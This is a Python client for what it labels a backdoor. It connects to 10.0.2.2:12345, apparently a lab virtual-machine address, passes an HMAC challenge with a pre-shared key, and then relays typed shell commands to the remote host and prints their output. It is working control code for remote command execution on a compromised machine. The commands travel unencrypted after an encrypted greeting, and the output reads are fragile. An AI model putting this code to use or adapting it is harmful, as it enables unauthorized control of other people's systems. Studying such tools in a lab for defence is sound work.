import base64
import hashlib
import hmac
import os
import socket
import struct

from cryptography.fernet import Fernet

# Configure the client.
SERVER_HOST = "10.0.2.2"
SERVER_PORT = 12345
PSK_ENV_VAR = "BACKDOOR_PSK"
NONCE_SIZE = 32
AUTH_TIMEOUT_SECONDS = 10


def load_psk() -> bytes:
    """Load the pre-shared key without storing it in source control."""
    psk = os.environ.get(PSK_ENV_VAR)
    if not psk:
        raise RuntimeError(f"Set the {PSK_ENV_VAR} environment variable before starting the client.")
    if len(psk) < 16:
        raise RuntimeError(f"{PSK_ENV_VAR} must contain at least 16 characters.")
    return psk.encode("utf-8")


def fernet_from_psk(psk: bytes) -> Fernet:
    """Derive Fernet's required URL-safe key format from the shared PSK."""
    key = base64.urlsafe_b64encode(hashlib.sha256(psk).digest())
    return Fernet(key)


def recv_exact(sock: socket.socket, size: int) -> bytes:
    """Receive exactly size bytes or fail if the server disconnects."""
    received = bytearray()
    while len(received) < size:
        chunk = sock.recv(size - len(received))
        if not chunk:
            raise ConnectionError("Server disconnected during authentication.")
        received.extend(chunk)
    return bytes(received)


def main() -> None:
    try:
        psk = load_psk()
    except RuntimeError as error:
        raise SystemExit(error) from error
    fernet = fernet_from_psk(psk)

    message = "Hello hello, server! This is the client."

    try:
        with socket.create_connection((SERVER_HOST, SERVER_PORT), timeout=AUTH_TIMEOUT_SECONDS) as client_socket:
            print(f"Connected to server: {SERVER_HOST}:{SERVER_PORT}")

            nonce = recv_exact(client_socket, NONCE_SIZE)
            auth_tag = hmac.new(psk, nonce, hashlib.sha256).digest()
            client_socket.sendall(auth_tag)

            if recv_exact(client_socket, 2) != b"OK":
                print("Server rejected the pre-shared key.")
                return

            encrypted_message = fernet.encrypt(message.encode("utf-8"))
            client_socket.sendall(struct.pack("!I", len(encrypted_message)) + encrypted_message)
            print(f"Authenticated and sent encrypted message: {message}")

            while True:
              command = input("Enter command (or 'quit' to exit): ")
              if command.lower() == 'quit':
                break

              client_socket.send(command.encode())
              stdout = client_socket.recv(1024).decode()
              stderr = client_socket.recv(1024).decode()

              print("Command output:")
              print(stdout)
              print(stderr)
              
    except (ConnectionError, OSError) as error:
        print(f"Failed to connect or authenticate: {error}")


if __name__ == "__main__":
    main()
